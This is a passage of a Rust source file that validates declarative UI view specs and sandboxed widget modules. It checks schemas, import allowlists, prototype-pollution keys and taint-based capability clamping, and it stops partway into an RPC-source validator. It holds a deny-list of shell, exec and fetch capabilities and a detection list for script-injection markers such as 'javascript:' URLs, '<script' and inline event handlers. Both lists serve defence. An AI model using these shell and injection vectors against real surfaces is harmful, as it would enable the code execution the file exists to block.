//! Pre-mount validation gate for declarative `ViewSpec` (Tier 2) and sandboxed
//! `@imp/*` ESM `WidgetSpec` v2 (Tier 3) surfaces.

use impromptu_core::child::ChildProcessGroup;
use impromptu_store::{validate_identifier, StoreRead};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::BTreeMap;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::{Duration, Instant};

pub const MAX_VIEW_SPEC_BYTES: usize = 32 * 1024;
pub const MAX_VIEW_ATOMS: usize = 64;
pub const MAX_VIEW_DEPTH: usize = 5;
pub const MAX_WIDGET_SOURCE_BYTES: usize = 64 * 1024;
pub const DEFAULT_TSC_TIMEOUT: Duration = Duration::from_secs(5);
pub const MAX_TSC_OUTPUT_BYTES: usize = 64 * 1024;

const WIDGET_SANDBOX_DTS: &str = include_str!("widget_sandbox.d.ts");

fn is_allowed_sdk_import(spec: &str) -> bool {
    if matches!(spec, "@imp/sdk" | "@imp/theme") {
        return true;
    }
    if let Some(rest) = spec.strip_prefix("@imp/theme/") {
        return is_clean_rel_import(rest);
    }
    if let Some(rest) = spec.strip_prefix("@imp/components/") {
        return rest.ends_with(".js") && !rest.contains('/') && is_clean_rel_import(rest);
    }
    if let Some(rest) = spec.strip_prefix("@imp/core/") {
        let stem = rest.strip_suffix(".js").unwrap_or(rest);
        if matches!(
            stem,
            "client" | "platform" | "sw" | "transports/sse_worker" | "transports/store" | "webmcp/server"
        ) {
            return false;
        }
        return is_clean_rel_import(rest);
    }
    false
}

fn is_clean_rel_import(rel: &str) -> bool {
    !rel.is_empty()
        && !rel.starts_with('/')
        && !rel.ends_with('/')
        && rel.split('/').all(|seg| {
            !seg.is_empty()
                && !seg.starts_with('.')
                && seg.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
        })
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum DoorClass {
    #[serde(rename = "two_way", alias = "two-way")]
    TwoWay,
    #[serde(rename = "one_way", alias = "one-way")]
    OneWay,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct VerifyDiagnostic {
    pub path: String,
    pub code: String,
    pub message: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub hint: Option<String>,
}

impl VerifyDiagnostic {
    pub fn new(
        path: impl Into<String>,
        code: impl Into<String>,
        message: impl Into<String>,
        hint: Option<&str>,
    ) -> Self {
        Self {
            path: path.into(),
            code: code.into(),
            message: message.into(),
            hint: hint.map(str::to_string),
        }
    }
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ViewLayout {
    #[default]
    Stack,
    Grid,
    Split,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ViewRegion {
    Nav,
    Main,
    Detail,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum FilterOp {
    Eq,
    Neq,
    In,
    Contains,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum SortDir {
    Asc,
    Desc,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct FilterClause {
    pub path: String,
    pub op: FilterOp,
    pub value: Value,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct SortSpec {
    pub path: String,
    pub dir: SortDir,
}

/// Read-only RPC or same-origin `/api/...` data source for declarative `ViewSpec`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct RpcSourceSpec {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub endpoint: Option<String>,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub query: BTreeMap<String, String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub plugin: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub kind: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub action: Option<String>,
    #[serde(default, skip_serializing_if = "Value::is_null")]
    pub payload: Value,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub rows_path: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub poll_ms: Option<u64>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct StoreReadFilter {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub read: Option<StoreRead>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub rpc: Option<RpcSourceSpec>,
    #[serde(default)]
    pub store_id: Option<String>,
    #[serde(default)]
    pub r#where: Vec<FilterClause>,
    #[serde(default)]
    pub sort: Option<SortSpec>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ParamDef {
    #[serde(rename = "type")]
    pub param_type: ParamType,
    #[serde(default)]
    pub default: Value,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ParamType {
    String,
    Number,
    Boolean,
    StringList,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ConfirmSpec {
    pub title: String,
    pub summary: String,
    pub blast_radius: String,
    pub confirm_label: String,
    #[serde(default)]
    pub cancel_label: Option<String>,
    #[serde(default)]
    pub tone: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ViewActionSpec {
    pub label: String,
    pub door: DoorClass,
    pub capability: String,
    pub target: String,
    #[serde(default)]
    pub args: BTreeMap<String, Value>,
    #[serde(default)]
    pub undo: Option<BTreeMap<String, Value>>,
    #[serde(default)]
    pub confirm: Option<ConfirmSpec>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct TableColSpec {
    pub key: String,
    pub label: String,
    pub path: String,
    #[serde(default)]
    pub format: Option<ValueFormat>,
    #[serde(default)]
    pub numeric: bool,
    #[serde(default)]
    pub empty_label: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ValueFormat {
    Compact,
    Duration,
    TimePt,
    Pct,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct BoardLaneSpec {
    pub id: String,
    pub label: String,
    #[serde(default)]
    pub tone: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct KvFieldSpec {
    pub label: String,
    pub path: String,
    #[serde(default)]
    pub format: Option<ValueFormat>,
    #[serde(default)]
    pub empty_label: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct LabeledOption {
    pub id: String,
    pub label: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct FilterBarItem {
    pub param: String,
    pub label: String,
    #[serde(default)]
    pub options: Vec<LabeledOption>,
    #[serde(default)]
    pub from_source_field: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum MetricAgg {
    Count,
    Sum,
    Avg,
    Min,
    Max,
    Pct,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TextVariant {
    Heading,
    Body,
    Muted,
    Banner,
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ChartType {
    #[default]
    Line,
    Area,
    Bar,
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ChartYScale {
    #[default]
    Linear,
    Log,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ChartSeriesSpec {
    pub key: String,
    pub label: String,
    pub value_path: String,
    #[serde(default)]
    pub tone: Option<String>,
}

/// Closed 12-atom discriminated union for declarative zero-JS `ViewSpec`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case", deny_unknown_fields)]
pub enum ViewAtom {
    List {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        row_key: String,
        primary: String,
        #[serde(default)]
        secondary: Option<String>,
        #[serde(default)]
        badge: Option<String>,
        empty_label: String,
        #[serde(default)]
        select_as: Option<String>,
        #[serde(default)]
        row_actions: Vec<String>,
    },
    Feed {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        row_key: String,
        author: String,
        #[serde(default)]
        avatar_text: Option<String>,
        #[serde(default)]
        timestamp: Option<String>,
        body: String,
        #[serde(default)]
        role: Option<String>,
        #[serde(default)]
        chips: Vec<String>,
        #[serde(default)]
        unread: Option<String>,
        empty_label: String,
        #[serde(default)]
        select_as: Option<String>,
    },
    Table {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        row_key: String,
        columns: Vec<TableColSpec>,
        #[serde(default)]
        select_as: Option<String>,
        empty_label: String,
    },
    Board {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        row_key: String,
        lane_path: String,
        lanes: Vec<BoardLaneSpec>,
        card_title: String,
        #[serde(default)]
        card_meta: Option<String>,
        #[serde(default)]
        move_action: Option<String>,
        #[serde(default)]
        select_as: Option<String>,
        #[serde(default)]
        empty_lane_label: Option<String>,
    },
    Kv {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        #[serde(default)]
        source: Option<String>,
        #[serde(default)]
        bind: Option<String>,
        #[serde(default)]
        title: Option<String>,
        fields: Vec<KvFieldSpec>,
        #[serde(default)]
        empty_label: Option<String>,
    },
    Sparkline {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        value_path: String,
        label: String,
        unit: String,
        explain: String,
        #[serde(default)]
        tone: Option<String>,
        #[serde(default)]
        fill: bool,
        #[serde(default)]
        show_min_max: bool,
        empty_label: String,
    },
    Chart {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        label: String,
        unit: String,
        explain: String,
        #[serde(default)]
        chart_type: ChartType,
        x_path: String,
        #[serde(default)]
        y_path: Option<String>,
        #[serde(default)]
        series_path: Option<String>,
        #[serde(default)]
        series: Vec<ChartSeriesSpec>,
        #[serde(default)]
        y_scale: ChartYScale,
        empty_label: String,
    },
    FilterBar {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        #[serde(default)]
        source: Option<String>,
        #[serde(default)]
        search_param: Option<String>,
        #[serde(default)]
        placeholder: Option<String>,
        #[serde(default)]
        filters: Vec<FilterBarItem>,
        #[serde(default)]
        sort_param: Option<String>,
        #[serde(default)]
        sort_options: Vec<LabeledOption>,
    },
    MetricChip {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        label: String,
        source: String,
        agg: MetricAgg,
        #[serde(default)]
        value_path: Option<String>,
        unit: String,
        explain: String,
        #[serde(default)]
        tone: Option<String>,
        empty_label: String,
    },
    Text {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        variant: TextVariant,
        template: String,
        #[serde(default)]
        title: Option<String>,
        #[serde(default)]
        tone: Option<String>,
    },
    Button {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        label: String,
        action_id: String,
        #[serde(default)]
        args: BTreeMap<String, Value>,
        #[serde(default)]
        variant: Option<String>,
        #[serde(default)]
        icon: Option<String>,
    },
    ConfirmGate {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        action_id: String,
        trigger_label: String,
        title: String,
        summary: String,
        blast_radius: String,
        confirm_label: String,
        #[serde(default)]
        cancel_label: Option<String>,
        #[serde(default)]
        tone: Option<String>,
    },
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ViewSpec {
    pub v: u32,
    #[serde(default)]
    pub id: Option<String>,
    pub title: String,
    #[serde(default)]
    pub layout: ViewLayout,
    #[serde(default)]
    pub sources: BTreeMap<String, StoreReadFilter>,
    #[serde(default)]
    pub params: BTreeMap<String, ParamDef>,
    #[serde(default)]
    pub actions: BTreeMap<String, ViewActionSpec>,
    #[serde(default)]
    pub capabilities: Vec<String>,
    #[serde(default)]
    pub tainted: bool,
    #[serde(default, rename = "surfaceTainted", alias = "surface_tainted")]
    pub surface_tainted: bool,
    pub atoms: Vec<ViewAtom>,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct VerifiedViewSpec {
    pub spec: ViewSpec,
    pub effective_capabilities: Vec<String>,
    pub tainted: bool,
    #[serde(rename = "surfaceTainted")]
    pub surface_tainted: bool,
}

#[derive(Deserialize)]
struct WidgetVerifyRequestWire {
    title: String,
    module_ts: String,
    #[serde(default)]
    reads: Vec<String>,
    #[serde(default)]
    capabilities: Vec<String>,
    #[serde(default)]
    tainted: bool,
    #[serde(default, rename = "surfaceTainted")]
    surface_tainted_camel: bool,
    #[serde(default, rename = "surface_tainted")]
    surface_tainted_snake: bool,
}

impl From<WidgetVerifyRequestWire> for WidgetVerifyRequest {
    fn from(w: WidgetVerifyRequestWire) -> Self {
        Self {
            title: w.title,
            module_ts: w.module_ts,
            reads: w.reads,
            capabilities: w.capabilities,
            tainted: w.tainted || w.surface_tainted_camel || w.surface_tainted_snake,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(from = "WidgetVerifyRequestWire")]
pub struct WidgetVerifyRequest {
    pub title: String,
    pub module_ts: String,
    pub reads: Vec<String>,
    pub capabilities: Vec<String>,
    pub tainted: bool,
}

#[derive(Debug, Clone)]
pub struct WidgetVerifyOptions {
    pub tsc_bin: Option<PathBuf>,
    pub node_bin: Option<PathBuf>,
    pub tsc_timeout: Duration,
    pub require_tsc: bool,
    pub tmp_root: Option<PathBuf>,
}

impl Default for WidgetVerifyOptions {
    fn default() -> Self {
        Self {
            tsc_bin: None,
            node_bin: None,
            tsc_timeout: DEFAULT_TSC_TIMEOUT,
            require_tsc: false,
            tmp_root: None,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct VerifiedWidgetSpec {
    pub title: String,
    pub compiled_js: String,
    pub effective_capabilities: Vec<String>,
    pub tainted: bool,
    #[serde(rename = "surfaceTainted")]
    pub surface_tainted: bool,
    pub tsc_checked: bool,
}

/// Canonical `ui/SPEC.md` v2.0 three-door action class (`read | two-way | one-way`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum UiDoorClass {
    #[serde(rename = "read")]
    Read,
    #[serde(rename = "two-way", alias = "two_way")]
    TwoWay,
    #[serde(rename = "one-way", alias = "one_way")]
    OneWay,
}

impl UiDoorClass {
    pub fn parse(raw: &str) -> Option<Self> {
        match raw.trim() {
            "read" => Some(Self::Read),
            "two-way" | "two_way" => Some(Self::TwoWay),
            "one-way" | "one_way" => Some(Self::OneWay),
            _ => None,
        }
    }

    pub const fn is_read_only(self) -> bool {
        matches!(self, Self::Read)
    }
}

/// Canonical `ui/SPEC.md` v2.0 `CapabilityManifest` shared by `ui/core/doors.ts`,
/// `ui/src/api_ui_drive.rs`, and `surface_verify.rs`.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct CapabilityManifest {
    #[serde(default)]
    pub capabilities: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reads: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub writes: Option<Vec<String>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tainted: Option<bool>,
}

fn is_proto_segment(seg: &str) -> bool {
    matches!(
        seg,
        "__proto__"
            | "prototype"
            | "constructor"
            | "toString"
            | "valueOf"
            | "hasOwnProperty"
            | "isPrototypeOf"
            | "propertyIsEnumerable"
            | "toLocaleString"
            | "__defineGetter__"
            | "__defineSetter__"
            | "__lookupGetter__"
            | "__lookupSetter__"
    )
}

fn is_valid_capability_scope(scope: &str) -> bool {
    let body = scope.strip_suffix(":*").unwrap_or(scope);
    !body.is_empty()
        && body.len() <= 96
        && body.split([':', '.']).all(|s| !s.is_empty() && !is_proto_segment(s))
        && body
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b':'))
}

/// Validates a canonical `ui/SPEC.md` v2.0 `Capability` string.
pub fn is_valid_ui_capability(raw: &str) -> bool {
    if matches!(
        raw,
        "ui.read"
            | "ui.navigate"
            | "ui.select"
            | "ui.layout"
            | "ui.clipboard"
            | "state.read"
            | "state.write"
            | "plugin.action"
            | "agent.spawn"
            | "shell"
    ) {
        return true;
    }
    raw.split_once(':').is_some_and(|(base, scope)| {
        matches!(base, "state.read" | "state.write" | "plugin.action")
            && is_valid_capability_scope(scope)
    })
}

/// Strict v2.0 taint-survival predicate (`ui/core/doors.ts::isReadOnlyCapability`):
/// only `ui.read` and `state.read[:<scope>]` survive `surfaceTainted` (strips `ui.navigate`,
/// `ui.select`, `ui.layout`, `ui.clipboard`, `state.write[:*]`, `plugin.action[:*]`,
/// `agent.spawn`, and `shell`).
pub fn is_taint_safe_capability(cap: &str) -> bool {
    cap == "ui.read"
        || cap == "state.read"
        || (cap.starts_with("state.read:") && is_valid_ui_capability(cap))
}

/// Clamps a [`CapabilityManifest`] to strict read-only when `surface_tainted` or
/// `manifest.tainted == Some(true)` (`ui/SPEC.md` §3.5, §5.3).
pub fn clamp_tainted_manifest(
    manifest: &CapabilityManifest,
    surface_tainted: bool,
) -> CapabilityManifest {
    let tainted = surface_tainted || manifest.tainted == Some(true);
    if !tainted {
        return CapabilityManifest {
            capabilities: manifest
                .capabilities
                .iter()
                .filter(|c| is_valid_ui_capability(c))
                .cloned()
                .collect(),
            reads: manifest.reads.clone(),
            writes: manifest.writes.clone(),
            tainted: manifest.tainted,
        };
    }
    CapabilityManifest {
        capabilities: manifest
            .capabilities
            .iter()
            .filter(|c| is_taint_safe_capability(c))
            .cloned()
            .collect(),
        reads: manifest.reads.clone(),
        writes: None,
        tainted: Some(true),
    }
}

/// Extracts unified `surfaceTainted` state from a UI snapshot or drive payload, checking
/// `surfaceTainted`, `surface_tainted`, and visible `tree[*].tainted` nodes (bounded depth).
pub fn detect_surface_tainted(val: &Value) -> bool {
    fn walk_tree(nodes: &[Value], depth: usize) -> bool {
        if depth > 16 {
            return true;
        }
        nodes.iter().any(|n| {
            n.get("tainted").and_then(Value::as_bool) == Some(true)
                || n.get("surfaceTainted").and_then(Value::as_bool) == Some(true)
                || n.get("surface_tainted").and_then(Value::as_bool) == Some(true)
                || n.get("children")
                    .and_then(Value::as_array)
                    .is_some_and(|ch| walk_tree(ch, depth + 1))
        })
    }
    let Some(obj) = val.as_object() else {
        return false;
    };
    obj.get("surfaceTainted").and_then(Value::as_bool) == Some(true)
        || obj.get("surface_tainted").and_then(Value::as_bool) == Some(true)
        || obj.get("tainted").and_then(Value::as_bool) == Some(true)
        || obj.get("tree").and_then(Value::as_array).is_some_and(|t| walk_tree(t, 0))
}

/// Inspects a serialized WebMCP `ProjectedTool` JSON value and returns its validated
/// `(name, UiDoorClass, all_caps_taint_safe)` tuple.
pub fn classify_projected_tool(tool: &Value) -> Option<(&str, UiDoorClass, bool)> {
    let obj = tool.as_object()?;
    let name = obj.get("name").and_then(Value::as_str)?.trim();
    if name.is_empty() {
        return None;
    }
    let ann = obj.get("annotations").and_then(Value::as_object);
    let door_raw = ann
        .and_then(|a| a.get("door"))
        .or_else(|| obj.get("door"))
        .and_then(Value::as_str)?;
    let door = UiDoorClass::parse(door_raw)?;
    let destructive = ann
        .and_then(|a| a.get("destructiveHint"))
        .and_then(Value::as_bool)
        .unwrap_or(false);
    let caps_val = ann.and_then(|a| a.get("capabilities")).or_else(|| obj.get("capabilities"));
    let caps_safe = match caps_val {
        None => true,
        Some(Value::Array(arr)) => arr
            .iter()
            .all(|v| v.as_str().is_some_and(is_taint_safe_capability)),
        Some(_) => false,
    };
    let ro_hint_ok = ann.and_then(|a| a.get("readOnlyHint")).and_then(Value::as_bool) != Some(false);
    Some((name, door, door.is_read_only() && !destructive && ro_hint_ok && caps_safe))
}

/// Bounds a projected WebMCP tool list to `<= max_tools` and clamps to strict read-only tools
/// whenever `surface_tainted` is `true` (`ui/SPEC.md` §5.1, §5.3).
pub fn clamp_projected_tools(tools: &[Value], surface_tainted: bool, max_tools: usize) -> Vec<Value> {
    tools
        .iter()
        .filter(|t| {
            !surface_tainted
                || classify_projected_tool(t)
                    .is_some_and(|(_, door, safe)| door.is_read_only() && safe)
        })
        .take(max_tools)
        .cloned()
        .collect()
}

/// Validates a relay/tab/tool identifier (`^[A-Za-z0-9._:-]{1,128}$`, no prototype keys).
pub fn is_valid_drive_id(raw: &str) -> bool {
    !raw.is_empty()
        && raw.len() <= 128
        && !is_proto_segment(raw)
        && raw
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b':' | b'-'))
}

/// Returns `true` if `val` contains any prototype-pollution key or exceeds nesting depth 24.
pub fn has_proto_key(val: &Value, depth: usize) -> bool {
    depth > 24
        || match val {
            Value::Object(m) => {
                m.iter().any(|(k, v)| is_proto_segment(k) || has_proto_key(v, depth + 1))
            }
            Value::Array(a) => a.iter().any(|v| has_proto_key(v, depth + 1)),
            _ => false,
        }
}

pub fn is_read_only_capability(cap: &str) -> bool {
    let c = cap.trim();
    is_taint_safe_capability(c)
        || c == "store.read"
        || c.starts_with("store.read:")
        || c == "api.read"
        || c.starts_with("api.read:")
        || c == "ui.select"
        || c == "ui.filter"
}

fn matches_denied_tool_prefix(s: &str) -> bool {
    const DENIED_PREFIXES: &[&str] =
        &["shell", "agent.spawn", "bash", "sh", "exec", "fs.write", "web.fetch"];
    DENIED_PREFIXES.iter().any(|p| {
        s == *p
            || s.starts_with(&format!("{p}."))
            || s.starts_with(&format!("{p}:"))
            || s.starts_with(&format!("{p}/"))
    })
}

pub fn is_denied_surface_capability(cap: &str) -> bool {
    let c = cap.trim().to_ascii_lowercase();
    if c.is_empty() || matches_denied_tool_prefix(&c) {
        return true;
    }
    c.strip_prefix("tools.call:")
        .is_some_and(matches_denied_tool_prefix)
}

pub fn clamp_capabilities(caps: &[String], tainted: bool) -> Vec<String> {
    caps.iter()
        .filter(|c| !is_denied_surface_capability(c))
        .filter(|c| !tainted || is_read_only_capability(c))
        .cloned()
        .collect()
}

fn validate_capabilities(
    caps: &[String],
    path_prefix: &str,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    for (idx, cap) in caps.iter().enumerate() {
        let p = format!("{path_prefix}[{idx}]");
        if is_denied_surface_capability(cap) {
            diags.push(VerifyDiagnostic::new(
                p,
                "capability_denied",
                format!("capability '{cap}' is forbidden for generated UI surfaces"),
                Some("Use store.read/store.write/ui.select/ui.filter or a registered One-Way plugin action."),
            ));
        }
    }
}

fn is_safe_binding_path(raw: &str) -> bool {
    let s = raw.trim();
    let valid_prefix = s.starts_with("$row.")
        || s.starts_with("$params.")
        || s.starts_with("$selected.")
        || s.starts_with("$arg.")
        || s.starts_with("$prev.")
        || s == "$selected";
    if !valid_prefix {
        return false;
    }
    let body = &s[1..];
    !body.is_empty()
        && !body.ends_with('.')
        && !body.contains("..")
        && !body
            .split('.')
            .any(|seg| matches!(seg, "__proto__" | "prototype" | "constructor"))
        && body
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'.' || b == b'-')
}

fn check_path_field(raw: &str, path: &str, diags: &mut Vec<VerifyDiagnostic>) {
    if !is_safe_binding_path(raw) {
        diags.push(VerifyDiagnostic::new(
            path,
            "invalid_binding_path",
            format!("binding path '{raw}' must be a safe dotted $row/$params/$selected/$arg/$prev path"),
            Some("Example: '$row.body.status' or '$selected.id' (no expressions or eval)."),
        ));
    }
}

fn contains_raw_hex_color(s: &str) -> bool {
    let bytes = s.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'#' {
            let prev_word = i > 0 && (bytes[i - 1].is_ascii_alphanumeric() || bytes[i - 1] == b'_');
            if !prev_word {
                let mut j = i + 1;
                while j < bytes.len() && bytes[j].is_ascii_hexdigit() {
                    j += 1;
                }
                let len = j - (i + 1);
                let next_word = j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || bytes[j] == b'_');
                if matches!(len, 3 | 4 | 6 | 8) && !next_word {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

fn scan_untrusted_text(raw: &str, path: &str, diags: &mut Vec<VerifyDiagnostic>) {
    let low = raw.to_ascii_lowercase();
    for (needle, code, msg) in [
        ("javascript:", "forbidden_url", "javascript: URLs are forbidden"),
        ("data:text/html", "forbidden_url", "data:text/html URLs are forbidden"),
        ("http://", "forbidden_url", "external http:// URLs are forbidden in ViewSpec"),
        ("https://", "forbidden_url", "external https:// URLs are forbidden in ViewSpec"),
        ("<script", "forbidden_html", "raw <script> markup is forbidden in ViewSpec"),
        ("onerror=", "forbidden_html", "inline event handlers are forbidden in ViewSpec"),
        ("onload=", "forbidden_html", "inline event handlers are forbidden in ViewSpec"),
        ("!important", "forbidden_css", "!important overrides are forbidden"),
    ] {
        if low.contains(needle) {
            diags.push(VerifyDiagnostic::new(path, code, msg, None));
        }
    }
    if contains_raw_hex_color(raw) {
        diags.push(VerifyDiagnostic::new(
            path,
            "raw_hex_color",
            "raw hex color literals are forbidden; use semantic tones/tokens",
            Some("Use tone: 'accent' | 'ok' | 'warn' | 'bad' instead of #hex."),
        ));
    }
}

fn scan_json_value(v: &Value, path: &str, depth: usize, diags: &mut Vec<VerifyDiagnostic>) {
    if depth > MAX_VIEW_DEPTH * 3 {
        diags.push(VerifyDiagnostic::new(
            path,
            "depth_exceeded",
            "ViewSpec JSON exceeds maximum structural nesting depth",
            None,
        ));
        return;
    }
    match v {
        Value::String(s) => scan_untrusted_text(s, path, diags),
        Value::Array(items) => {
            for (i, item) in items.iter().enumerate() {
                scan_json_value(item, &format!("{path}[{i}]"), depth + 1, diags);
            }
        }
        Value::Object(map) => {
            for (k, val) in map {
                scan_json_value(val, &format!("{path}.{k}"), depth + 1, diags);
            }
        }
        _ => {}
    }
}

fn validate_store_read(
    read: &StoreRead,
    path: &str,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    match read {
        StoreRead::TableGet { table, .. } | StoreRead::TableQuery { table, .. } => {
            if let Err(e) = validate_identifier("table", table) {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.table"),
                    "invalid_identifier",
                    e,
                    None,
                ));
            }
        }
        StoreRead::Node { id } => {
            if id.trim().is_empty() {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.id"),
                    "empty_field",
                    "StoreRead::Node.id must be non-empty",
                    None,
                ));
            }
        }
        StoreRead::Nodes { limit, .. }
        | StoreRead::EventsSince { limit, .. }
        | StoreRead::NodeTagEntries { limit, .. } => {
            if limit.is_some_and(|n| n > 1000) {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.limit"),
                    "limit_too_large",
                    "StoreRead limit must be <= 1000",
                    None,
                ));
            }
        }
        StoreRead::Snapshot { reads } => {
            if reads.len() > impromptu_store::MAX_SNAPSHOT_READS {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.reads"),
                    "limit_too_large",
                    format!(
                        "StoreRead::Snapshot reads count must be <= {}",
                        impromptu_store::MAX_SNAPSHOT_READS
                    ),
                    None,
                ));
            }
            for (idx, sub) in reads.iter().enumerate() {
                if matches!(sub, StoreRead::Snapshot { .. }) {
                    diags.push(VerifyDiagnostic::new(
                        format!("{path}.reads[{idx}]"),
                        "nested_snapshot",
                        "nested StoreRead::Snapshot is not allowed",
                        None,
                    ));
                } else {
                    validate_store_read(sub, &format!("{path}.reads[{idx}]"), diags);
                }
            }
        }
        StoreRead::Edges { .. }
        | StoreRead::TagCounts { .. }
        | StoreRead::HeadSeq
        | StoreRead::AfterCursor
        | StoreRead::SyncMeta => {}
    }
}

fn require_non_empty(val: &str, path: &str, code: &str, msg: &str, diags: &mut Vec<VerifyDiagnostic>) {
    if val.trim().is_empty() {
        diags.push(VerifyDiagnostic::new(path, code, msg, None));
    }
}

fn is_safe_rows_path(raw: &str) -> bool {
    let s = raw.trim();
    if s.is_empty() || s.starts_with('.') || s.ends_with('.') || s.contains("..") {
        return false;
    }
    s.split('.').all(|seg| {
        !seg.is_empty()
            && !matches!(seg, "__proto__" | "prototype" | "constructor")
            && seg.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
    })
}

fn validate_rpc_source(
    rpc: &RpcSourceSpec,
    path: &str,
    tainted: bool,
    diags: &mut Vec<VerifyDiagnostic>,
) {
